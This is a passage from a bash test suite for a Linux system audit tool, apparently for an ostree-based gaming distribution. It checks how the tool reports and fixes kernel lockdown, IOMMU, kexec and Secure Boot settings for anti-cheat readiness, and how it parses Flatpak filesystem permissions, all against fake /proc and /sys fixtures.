            && grep -q "^runuser -u $U -- flatpak override --user .*--filesystem=home org.kde.okular" "$W/fp-fix.txt" \
            && ! grep -q "flatpak override --user .*org.kde.gwenview" "$W/fp-fix.txt" \
            && ! grep -q 'com.visualstudio.code' "$W/fp-fix.txt" && echo "flatpak-low-preset"
    )

    # Flatpak host permissions: host and / become home (same mode);
    # host-os/host-etc (system folders only) never gain home; an override
    # that removes host is respected.
    (
        f() { printf '[Context]\nfilesystems=%s\n' "$1" > "$W/fpp"; _flatpak_perm_flags "$W/fpp" | paste -sd, -; }
        [[ "$(f 'host;')" == host && "$(f 'host:ro;')" == hostro && "$(f 'host-os:ro;')" == hostos \
           && -z "$(f '/;')" && "$(f 'host;!host;host-etc;')" == hostos && "$(f 'host;!host:reset;')" == "" ]] && echo "flatpak-host-forms"
    )

    # Anti-cheat readiness: only for gaming; arguments already set wait for
    # a reboot instead of being offered again; runtime-only state and staged
    # deletions are caught; passthrough args are auto-removed while *_iommu=off
    # stays manual; handhelds (including handheld-hardware) skip IOMMU and
    # lockdown; firmware-off IOMMU is reported; non-ostree keeps all warnings
    # and stays manual; the fix allowlists its own arguments.
    (
        _eac_reset() {
            F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=()
            F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=()
            CHECK_NOTE["check_anticheat_ready"]=""; CHECK_NA["check_anticheat_ready"]=""
        }
        FINDINGS_FILE=""
        CURRENT_CHECK=check_anticheat_ready
        IS_OSTREE=1; IS_DECK=0; CHASSIS=desktop
        R_SL="$W/eac-sl"; mkdir -p "$R_SL/proc/sys/kernel" "$R_SL/sys/kernel/security" "$R_SL/sys/class/iommu" "$R_SL/bin"
        printf '#!/bin/sh\nprintf "SecureBoot enabled\\nSecureBoot validation is disabled in shim\\n"\n' > "$R_SL/bin/mokutil"
        chmod 755 "$R_SL/bin/mokutil"
        sb_shim_val=$(PATH="$R_SL/bin:$PATH" _secure_boot_state)
        _eac_reset
        USE_GAMING=0; check_anticheat_ready; [[ ${#F_TITLE[@]} -eq 0 ]] && na=1
        USE_GAMING=1; _secure_boot_state() { echo enabled; }
        _configured_kargs() { echo "rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        check_anticheat_ready
        [[ ${na:-0} -eq 1 && ${#F_TITLE[@]} -eq 0 && "${CHECK_NOTE[check_anticheat_ready]}" == *"after a reboot: kernel lockdown, IOMMU passthrough off, Intel IOMMU on, kexec off"* ]] && echo "anticheat-pending-and-gaming-only"
        # Staged lockdown=integrity (or confidentiality) with Secure Boot
        # disabled/unknown must warn, withhold autofix & F_WARN, print step-1
        # --delete-if-present before MOK enrollment / Secure Boot, and never
        # suggest rebooting. Also verifies _secure_boot_state rejected shim
        # validation-disabled ("mokutil --disable-validation") above.
        printf 'BOOT_IMAGE=/vmlinuz rhgb\n' > "$R_SL/proc/cmdline"
        printf '[none] integrity confidentiality\n' > "$R_SL/sys/kernel/security/lockdown"
        printf '0\n' > "$R_SL/proc/sys/kernel/kexec_load_disabled"
        AUDIT_ROOT="$R_SL"; _secure_boot_state() { echo disabled; }; _eac_reset
        check_anticheat_ready
        sl1=0
        [[ "$sb_shim_val" == "disabled" && ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_DETAIL[0]}" == *"lockdown=integrity is staged for the next boot, but Secure Boot is disabled"* \
           && "${F_MANUAL[0]}" == *"rpm-ostree kargs --delete-if-present=lockdown=integrity"*"Turn Secure Boot on"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"remove the staged lockdown argument before rebooting"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" != *"after a reboot"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" != *"after rebooting"* ]] && sl1=1
        # Secure Boot state 'unknown' uses natural phrasing ("could not be determined").
        _secure_boot_state() { echo unknown; }; _configured_kargs() { echo "rhgb"; }; _eac_reset
        check_anticheat_ready
        sl_unk=0
        [[ "${F_DETAIL[0]}" == *"Secure Boot state could not be determined"* \
           && "${F_DETAIL[0]}" != *"Secure Boot is unknown"* \
           && "${F_MANUAL[0]}" == *"Verify Secure Boot is enabled"* ]] && sl_unk=1
        _secure_boot_state() { echo disabled; }
        # BIOS-off IOMMU + kexec runtime mismatch + staged lockdown with SB off:
        # no "then reboot", no "or reboot", no "systemctl reboot", no dead F_WARN.
        printf 'BOOT_IMAGE=/vmlinuz rhgb iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_SL/proc/cmdline"
        _configured_kargs() { echo "rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }; _eac_reset
        check_anticheat_ready
        sl2=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_MANUAL[0]}" == *"rpm-ostree kargs --delete-if-present=lockdown=integrity"* \
           && "${F_MANUAL[0]}" != *"then reboot"* && "${F_MANUAL[0]}" != *"systemctl reboot"* \
           && "${F_DETAIL[0]}" != *"or reboot"* ]] && sl2=1
        # Missing IOMMU/kexec + iommu=pt with staged lockdown + SB off (ostree and non-ostree):
        # F_MANUAL carries step-1 delete AND full IOMMU hazard warning (amdgpu, vfio-pci, DMAR, recovery).
        printf 'BOOT_IMAGE=/vmlinuz rhgb iommu=pt\n' > "$R_SL/proc/cmdline"
        _configured_kargs() { echo "rhgb lockdown=integrity iommu=pt"; }; _eac_reset
        check_anticheat_ready
        sl3=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_DETAIL[0]}" == *"MOK Manager"* \
           && "${F_MANUAL[0]}" == *"--delete-if-present=lockdown=integrity"*"--delete-if-present=iommu=pt"* \
           && "${F_MANUAL[0]}" == *"amdgpu"* && "${F_MANUAL[0]}" == *"vfio-pci"* \
           && "${F_MANUAL[0]}" == *"DMAR"* && "${F_MANUAL[0]}" == *"previous ostree entry"* \
           && "${F_MANUAL[0]}" != *"--undo"* \
           && "${F_MANUAL[0]}" != *"systemctl reboot"* && "${F_MANUAL[0]}" != *"then reboot"* ]] && sl3=1
        IS_OSTREE=0; _eac_reset
        check_anticheat_ready
        sl4=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_MANUAL[0]}" != *"and reboot"* && "${F_MANUAL[0]}" != *"then reboot"* \
           && "${F_MANUAL[0]}" == *"amdgpu"* && "${F_MANUAL[0]}" == *"vfio-pci"* \
           && "${F_MANUAL[0]}" == *"DMAR"* && "${F_MANUAL[0]}" == *"previous bootloader entry"* \
           && "${F_MANUAL[0]}" == *"Remove the staged lockdown argument (lockdown=integrity)"* ]] && sl4=1
        # Unreadable /proc/cmdline + empty /sys/class/iommu + staged lockdown + SB off:
        # no "once booted with the IOMMU arguments".
        IS_OSTREE=1; rm -f "$R_SL/proc/cmdline"
        _configured_kargs() { echo "rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }; _eac_reset
        check_anticheat_ready
        sl5=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"after removing the staged lockdown argument"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" != *"once booted with the IOMMU arguments"* ]] && sl5=1
        # *_iommu=off manual block + staged lockdown + SB off also warns to remove first.
        printf 'BOOT_IMAGE=/vmlinuz rhgb intel_iommu=off\n' > "$R_SL/proc/cmdline"
        _configured_kargs() { echo "rhgb lockdown=integrity intel_iommu=off"; }; _eac_reset
        check_anticheat_ready
        sl6=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_MANUAL[0]}" == *"--delete-if-present=lockdown=integrity"*"--delete-if-present=intel_iommu=off"* ]] && sl6=1
        # Staged lockdown=confidentiality with SB off prints step-1 delete and
        # does not misreport active mode as confidentiality.
        AUDIT_ROOT="$FX"
        _configured_kargs() { echo "rhgb lockdown=confidentiality"; }; _eac_reset
        check_anticheat_ready
        [[ $sl1 -eq 1 && $sl_unk -eq 1 && $sl2 -eq 1 && $sl3 -eq 1 && $sl4 -eq 1 && $sl5 -eq 1 && $sl6 -eq 1 \
           && ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_DETAIL[0]}" == *"lockdown=confidentiality is staged for the next boot (running mode 'none')"* \
           && "${F_MANUAL[0]}" == *"rpm-ostree kargs --delete-if-present=lockdown=confidentiality"* \
           && "${F_DETAIL[0]}" != *"'confidentiality' mode"* ]] && echo "anticheat-staged-lockdown-sb-off"
        # Failed rpm-ostree kargs read on ostree (e.g. while lockdown is staged
        # unseen and Secure Boot is off): withhold autofix and reboot prompts,
        # include full IOMMU hazard in F_MANUAL, and use "item(s) need attention"
        # when all 4 args are already active on cmdline.
        _configured_kargs() { return 1; }; _secure_boot_state() { echo disabled; }; _eac_reset
        check_anticheat_ready
        kr1=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_DETAIL[0]}" == *"rpm-ostree kargs could not be read"* \
           && "${F_MANUAL[0]}" == *"amdgpu"* && "${F_MANUAL[0]}" == *"vfio-pci"* \
           && "${F_MANUAL[0]}" == *"DMAR"* && "${F_MANUAL[0]}" == *"previous ostree entry"* \
           && "${F_MANUAL[0]}" != *"--undo"* \
           && "${F_MANUAL[0]}" != *"systemctl reboot"* && "${F_MANUAL[0]}" != *"then reboot"* ]] && kr1=1
        R_KR="$W/eac-kr"; mkdir -p "$R_KR/proc/sys/kernel" "$R_KR/sys/kernel/security" "$R_KR/sys/class/iommu/ivhd0"
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_KR/proc/cmdline"
        printf 'none [integrity] confidentiality\n' > "$R_KR/sys/kernel/security/lockdown"
        printf '1\n' > "$R_KR/proc/sys/kernel/kexec_load_disabled"
        AUDIT_ROOT="$R_KR"; _secure_boot_state() { echo enabled; }; _eac_reset
        check_anticheat_ready
        [[ $kr1 -eq 1 && ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == *": 1 item(s) need attention" && -z "${F_FIX[0]}" ]] && echo "anticheat-kargs-read-failed"
        AUDIT_ROOT="$FX"
        apply_change() { printf '%s\n--\n%s\n--\n%s\n--\n%s\n' "$1" "$2" "${3:-}" "${4:-}" > "$W/eac.txt"; }
        # With Secure Boot on, all four kernel arguments are offered, with
        # IOMMU/DMA warning (amdgpu, VFIO, ostree rollback) and performance affect.
        _eac_reset
        _configured_kargs() { echo "rhgb"; }; _secure_boot_state() { echo enabled; }
        check_anticheat_ready
        [[ "${F_FIX[0]}" == *"fix_anticheat_kargs lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"* \
           && "${F_WARN[0]}" == *"IOMMU and DMA|"* && "${F_WARN[0]}" == *"Disabling IOMMU passthrough"* \
           && "${F_WARN[0]}" == *"amdgpu"* && "${F_WARN[0]}" == *"vfio-pci"* \
           && "${F_WARN[0]}" == *"previous ostree entry"* && "${F_AFFECT[0]}" == *"performance|"* ]] && echo "anticheat-lockdown-with-secure-boot"
        # Lockdown is named as stopping hibernation only when the fix adds it.
        [[ "${F_AFFECT[0]}" == *"lockdown!|"* ]] && _configured_kargs() { echo "rhgb lockdown=integrity"; } \
            && check_anticheat_ready && i=$(( ${#F_SEV[@]} - 1 )) \
            && [[ "${F_FIX[$i]}" == *"fix_anticheat_kargs iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1" \
            && "${F_AFFECT[$i]}" == *"anticheat+|"* && "${F_AFFECT[$i]}" == *"performance|"* \
            && "${F_AFFECT[$i]}" != *"lockdown"* ]] && echo "anticheat-lockdown-mark-only-when-added"
        # Active in BOTH running cmdline and next-boot kargs, with /sys/class/iommu/ivhd0: pass.
        # Also pass when kernel was built without kexec (no /proc/sys/kernel/kexec_load_disabled)
        # or when lockdown is in stricter confidentiality mode alongside lockdown=integrity.
        R_EAC="$W/eac-active"; mkdir -p "$R_EAC/proc/sys/kernel" "$R_EAC/sys/kernel/security" "$R_EAC/sys/class/iommu/ivhd0"
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_EAC/proc/cmdline"
        printf 'none [integrity] confidentiality\n' > "$R_EAC/sys/kernel/security/lockdown"
        printf '1\n' > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        _configured_kargs() { echo "rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        AUDIT_ROOT="$R_EAC"; _eac_reset
        check_anticheat_ready
        act1=0
        [[ ${#F_TITLE[@]} -eq 0 && "${CHECK_NOTE[check_anticheat_ready]}" == *"Kernel lockdown: integrity (lockdown=integrity)"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"IOMMU passthrough is disabled"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"Intel IOMMU is enabled"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"kexec is disabled"* ]] && act1=1
        rm -f "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        printf 'none integrity [confidentiality]\n' > "$R_EAC/sys/kernel/security/lockdown"
        _eac_reset; check_anticheat_ready
        [[ $act1 -eq 1 && ${#F_TITLE[@]} -eq 0 \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"Kernel lockdown: confidentiality (lockdown=integrity)"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"not supported by this kernel"* ]] && echo "anticheat-all-active-ok"
        printf 'none [integrity] confidentiality\n' > "$R_EAC/sys/kernel/security/lockdown"
        printf '1\n' > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        # Runtime lockdown=integrity/confidentiality + kexec=1 without cmdline tokens still fails;
        # lockdown=confidentiality is NEVER auto-deleted (only appends lockdown=integrity).
        printf 'BOOT_IMAGE=/vmlinuz rhgb iommu.passthrough=0 intel_iommu=on\n' > "$R_EAC/proc/cmdline"
        _configured_kargs() { echo "rhgb iommu.passthrough=0 intel_iommu=on"; }
        _eac_reset; check_anticheat_ready
        rt_ok=0
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs lockdown=integrity sysctl.kernel.kexec_load_disabled=1" ]] && rt_ok=1
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=confidentiality iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_EAC/proc/cmdline"
        printf 'none integrity [confidentiality]\n' > "$R_EAC/sys/kernel/security/lockdown"
        _configured_kargs() { echo "rhgb lockdown=confidentiality iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        _eac_reset; check_anticheat_ready
        [[ $rt_ok -eq 1 && "${F_FIX[0]}" == "fix_anticheat_kargs lockdown=integrity" ]] && echo "anticheat-runtime-only-not-enough"
        # With Secure Boot disabled and lockdown=confidentiality ALREADY running+configured,
        # confidentiality is never deleted and non-lockdown fixes (IOMMU/kexec) are NOT blocked;
        # if lockdown=integrity is newly staged with SB off, autofix IS blocked with step-1 delete.
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=confidentiality\n' > "$R_EAC/proc/cmdline"
        printf '0\n' > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        _configured_kargs() { echo "rhgb lockdown=confidentiality"; }
        _secure_boot_state() { echo disabled; }
        _eac_reset; check_anticheat_ready
        conf_sb_ok=0
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1" \
           && "${F_DETAIL[0]}" == *"active mode 'confidentiality'"* \
           && "${F_DETAIL[0]}" != *"kernel lockdown is off"* ]] && conf_sb_ok=1
        _configured_kargs() { echo "rhgb lockdown=integrity lockdown=confidentiality iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        _eac_reset; check_anticheat_ready
        conf_staged_sb_ok=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"Secure Boot is disabled"* \
           && "${F_MANUAL[0]}" == *"--delete-if-present=lockdown=integrity"* ]] && conf_staged_sb_ok=1
        # With Secure Boot enabled and BOTH integrity & confidentiality active+configured: pass (never downgrade!).
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity lockdown=confidentiality iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_EAC/proc/cmdline"
        printf '1\n' > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        _secure_boot_state() { echo enabled; }
        _eac_reset; check_anticheat_ready
        [[ $conf_sb_ok -eq 1 && $conf_staged_sb_ok -eq 1 && ${#F_TITLE[@]} -eq 0 \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"Kernel lockdown: confidentiality (lockdown=integrity)"* ]] && echo "anticheat-conf-lockdown-sb-off"
        # Already-configured kargs whose runtime state is wrong or unreadable
        # (empty lockdown sysfs or kexec still 0 / existing unreadable sysctl)
        # fail without offering a no-op append fix whose undo would delete them.
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_EAC/proc/cmdline"
        _configured_kargs() { echo "rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        : > "$R_EAC/sys/kernel/security/lockdown"
        printf '0\n' > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        _eac_reset; check_anticheat_ready
        mm1=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"could not be read (lockdown mode is 'unavailable')"* \
           && "${F_DETAIL[0]}" == *"kernel.kexec_load_disabled is still 0"* ]] && mm1=1
        printf 'none [integrity] confidentiality\n' > "$R_EAC/sys/kernel/security/lockdown"
        : > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        _eac_reset; check_anticheat_ready
        [[ $mm1 -eq 1 && ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"/proc/sys/kernel/kexec_load_disabled could not be read"* ]] && echo "anticheat-runtime-mismatch-no-noop-fix"
        printf '1\n' > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        # Staged deletion of a currently active argument is caught before reboot.
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_EAC/proc/cmdline"
        printf 'none [integrity] confidentiality\n' > "$R_EAC/sys/kernel/security/lockdown"
        _configured_kargs() { echo "rhgb lockdown=integrity intel_iommu=on"; }
        _eac_reset; check_anticheat_ready
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs iommu.passthrough=0 sysctl.kernel.kexec_load_disabled=1" ]] && echo "anticheat-staged-deletion-caught"
        # Active kargs but empty /sys/class/iommu (VT-d on Intel, AMD-Vi on AMD):
        # manual firmware finding ("setting(s)", not "kernel setting(s)"), no fix.
        _configured_kargs() { echo "rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        rmdir "$R_EAC/sys/class/iommu/ivhd0"
        printf 'vendor_id\t: GenuineIntel\n' > "$R_EAC/proc/cpuinfo"
        _eac_reset; check_anticheat_ready
        bios_intel=0
        [[ ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == *": 1 setting(s) missing" && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"enable VT-d in your UEFI/BIOS"* \
           && "${F_MANUAL[0]}" == *"UEFI/BIOS setup"* ]] && bios_intel=1
        printf 'vendor_id\t: AuthenticAMD\n' > "$R_EAC/proc/cpuinfo"
        _eac_reset; check_anticheat_ready
        [[ $bios_intel -eq 1 && ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == *": 1 setting(s) missing" && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"enable IOMMU / AMD-Vi in your UEFI/BIOS"* ]] && echo "anticheat-bios-iommu-off"
        # Unreadable /proc/cmdline fails closed for all four arguments, uses
        # non-contradictory wording, and never claims unverified IOMMU args are
        # active or already configured.
        R_NOCMD="$W/eac-nocmd"; mkdir -p "$R_NOCMD/proc/sys/kernel" "$R_NOCMD/sys/kernel/security" "$R_NOCMD/sys/class/iommu"
        printf 'none [integrity] confidentiality\n' > "$R_NOCMD/sys/kernel/security/lockdown"
        printf '1\n' > "$R_NOCMD/proc/sys/kernel/kexec_load_disabled"
        AUDIT_ROOT="$R_NOCMD"; _configured_kargs() { echo "rhgb"; }; _secure_boot_state() { echo enabled; }; _eac_reset
        check_anticheat_ready
        nc1=0
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1" \
           && "${F_DETAIL[0]}" == *"/proc/cmdline could not be read"* \
           && "${F_DETAIL[0]}" == *"lockdown=integrity is not in the next-boot kernel arguments (the running command line could not be read)"* \
           && "${F_DETAIL[0]}" == *"sysctl.kernel.kexec_load_disabled=1 is not in the next-boot kernel arguments (the running command line could not be read)"* \
           && "${F_DETAIL[0]}" != *"arguments are active"* \
           && "${F_DETAIL[0]}" != *"already configured"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"IOMMU is not active under /sys/class/iommu"* ]] && nc1=1
        _configured_kargs() { echo "rhgb lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        _eac_reset; check_anticheat_ready
        [[ $nc1 -eq 1 && ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${F_DETAIL[0]}" == *"/proc/cmdline could not be read"* \
           && "${F_DETAIL[0]}" != *"arguments are active"* \
           && "${F_DETAIL[0]}" != *"already configured"* \
           && "${CHECK_NOTE[check_anticheat_ready]}" != *"Set, takes effect after a reboot"* ]] && echo "anticheat-unreadable-cmdline"
        AUDIT_ROOT="$R_EAC"
        # Passthrough args (iommu=pt, amd_iommu=pt, iommu.passthrough=1) are
        # auto-removed when no *_iommu=off is set; when *_iommu=off (intel_iommu=off
        # or amd_iommu=off) is set, IOMMU stays manual; if an autofix IS offered
        # for lockdown/kexec alongside *_iommu=off, it must NOT attach IOMMU/DMA
        # warnings or performance affect to that non-IOMMU fix.
        mkdir -p "$R_EAC/sys/class/iommu/ivhd0"
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity iommu=pt amd_iommu=pt iommu.passthrough=1 iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1\n' > "$R_EAC/proc/cmdline"
        _configured_kargs() { echo "rhgb lockdown=integrity iommu=pt amd_iommu=pt iommu.passthrough=1 iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1"; }
        _eac_reset; check_anticheat_ready
        pt_ok=0
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs delete:iommu=pt delete:iommu.passthrough=1 delete:amd_iommu=pt" \
           && "${F_WARN[0]}" == *"Removing conflicting IOMMU passthrough/disable arguments"* \
           && "${F_MANUAL[0]}" == *"--delete-if-present=iommu=pt --delete-if-present=iommu.passthrough=1 --delete-if-present=amd_iommu=pt"* ]] && pt_ok=1
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=integrity intel_iommu=off iommu=pt sysctl.kernel.kexec_load_disabled=1\n' > "$R_EAC/proc/cmdline"
        _configured_kargs() { echo "rhgb lockdown=integrity intel_iommu=off iommu=pt sysctl.kernel.kexec_load_disabled=1"; }
        _eac_reset; check_anticheat_ready
        off_manual_ok=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" && -z "${F_WARN[0]}" \
           && "${F_MANUAL[0]}" == *"--delete-if-present=intel_iommu=off --delete-if-present=iommu=pt"* \
           && "${F_MANUAL[0]}" == *"amdgpu"* && "${F_MANUAL[0]}" == *"vfio-pci"* \
           && "${F_MANUAL[0]}" == *"DMAR"* && "${F_MANUAL[0]}" == *"previous ostree entry"* \
           && "${F_MANUAL[0]}" != *"--undo"* ]] && off_manual_ok=1
        printf 'BOOT_IMAGE=/vmlinuz rhgb amd_iommu=off\n' > "$R_EAC/proc/cmdline"
        printf '[none] integrity confidentiality\n' > "$R_EAC/sys/kernel/security/lockdown"
        printf '0\n' > "$R_EAC/proc/sys/kernel/kexec_load_disabled"
        _configured_kargs() { echo "rhgb amd_iommu=off"; }
        _eac_reset; check_anticheat_ready
        [[ $pt_ok -eq 1 && $off_manual_ok -eq 1 \
           && "${F_FIX[0]}" == "fix_anticheat_kargs lockdown=integrity sysctl.kernel.kexec_load_disabled=1" \
           && "${F_WARN[0]}" != *"IOMMU and DMA|"* \
           && "${F_AFFECT[0]}" != *"performance|"* \
           && "${F_MANUAL[0]}" == *"--delete-if-present=amd_iommu=off"* \
           && "${F_MANUAL[0]}" == *"amdgpu"* ]] && echo "anticheat-conflicting-kargs"
        # Handhelds (IS_DECK, Valve vendor, SMBIOS 30-32, or handheld-hardware)
        # skip IOMMU and lockdown; Valve hardware is NEVER told to enable Secure
        # Boot; laptops with USE_PORTABLE=1 do NOT skip them.
        AUDIT_ROOT="$FX"; _configured_kargs() { echo "rhgb iommu=pt"; }; _secure_boot_state() { echo enabled; }
        IS_DECK=1; CHASSIS=handset; _eac_reset
        check_anticheat_ready
        hh_ok=0
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs sysctl.kernel.kexec_load_disabled=1" \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"IOMMU: not required on handheld devices"* \
           && "${F_DETAIL[0]}" == *"TDP controls"* \
           && "${F_AFFECT[0]}" != *"performance"* && "${F_AFFECT[0]}" != *"lockdown"* ]] && hh_ok=1
        # Non-deck handheld detected via handheld-hardware helper, and accurate
        # confidentiality wording on a handheld (active only, not staged).
        R_HH="$W/eac-hh"; mkdir -p "$R_HH/proc/sys/kernel" "$R_HH/sys/kernel/security" "$R_HH/usr/libexec/hwsupport" "$R_HH/sys/class/dmi/id"
        printf 'BOOT_IMAGE=/vmlinuz rhgb lockdown=confidentiality\n' > "$R_HH/proc/cmdline"
        printf 'none integrity [confidentiality]\n' > "$R_HH/sys/kernel/security/lockdown"
        printf '0\n' > "$R_HH/proc/sys/kernel/kexec_load_disabled"
        printf '#!/bin/sh\nexit 0\n' > "$R_HH/usr/libexec/hwsupport/handheld-hardware"
        chmod 755 "$R_HH/usr/libexec/hwsupport/handheld-hardware"
        AUDIT_ROOT="$R_HH"; IS_DECK=0; CHASSIS=laptop; _configured_kargs() { echo "rhgb"; }; _eac_reset
        check_anticheat_ready
        hh_hw_ok=0
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs sysctl.kernel.kexec_load_disabled=1" \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"IOMMU: not required on handheld devices"* \
           && "${F_DETAIL[0]}" == *"active ('confidentiality')"* \
           && "${F_DETAIL[0]}" == *"will not change lockdown on a handheld"* ]] && hh_hw_ok=1
        # Desktop/HTPC on Deck image: handheld-hardware exits 1, no Valve/30-32 -> NOT a handheld.
        printf '#!/bin/sh\nexit 1\n' > "$R_HH/usr/libexec/hwsupport/handheld-hardware"
        printf 'BOOT_IMAGE=/vmlinuz rhgb\n' > "$R_HH/proc/cmdline"
        printf '[none] integrity confidentiality\n' > "$R_HH/sys/kernel/security/lockdown"
        IS_DECK=1; CHASSIS=desktop; _configured_kargs() { echo "rhgb"; }; _eac_reset
        check_anticheat_ready
        deck_desktop_ok=0
        [[ "${F_FIX[0]}" == "fix_anticheat_kargs lockdown=integrity iommu.passthrough=0 intel_iommu=on sysctl.kernel.kexec_load_disabled=1" ]] && deck_desktop_ok=1
        # Valve vendor (Steam Deck): handheld-hardware exits 1, sys_vendor=Valve -> IS handheld,
        # and with staged lockdown + SB off must NEVER tell owner to turn Secure Boot on!
        printf 'Valve\n' > "$R_HH/sys/class/dmi/id/sys_vendor"
        IS_DECK=0; CHASSIS=unknown; _secure_boot_state() { echo disabled; }
        _configured_kargs() { echo "rhgb lockdown=integrity"; }; _eac_reset
        check_anticheat_ready
        hh_valve_ok=0
        [[ ${#F_TITLE[@]} -eq 1 && -z "${F_FIX[0]}" \
           && "${CHECK_NOTE[check_anticheat_ready]}" == *"IOMMU: not required on handheld devices"* \
           && "${F_DETAIL[0]}" == *"do not enable Secure Boot"* \
           && "${F_MANUAL[0]}" == *"--delete-if-present=lockdown=integrity"* \
           && "${F_MANUAL[0]}" != *"Turn Secure Boot on"* ]] && hh_valve_ok=1
        rm -f "$R_HH/sys/class/dmi/id/sys_vendor"
        # Unrecognized handheld: handheld-hardware exits 1, BUT SMBIOS chassis 30 -> IS a handheld.
        printf '30\n' > "$R_HH/sys/class/dmi/id/chassis_type"
        IS_DECK=0; CHASSIS=unknown; _secure_boot_state() { echo enabled; }; _configured_kargs() { echo "rhgb"; }; _eac_reset
        check_anticheat_ready
        hh_dmi_ok=0
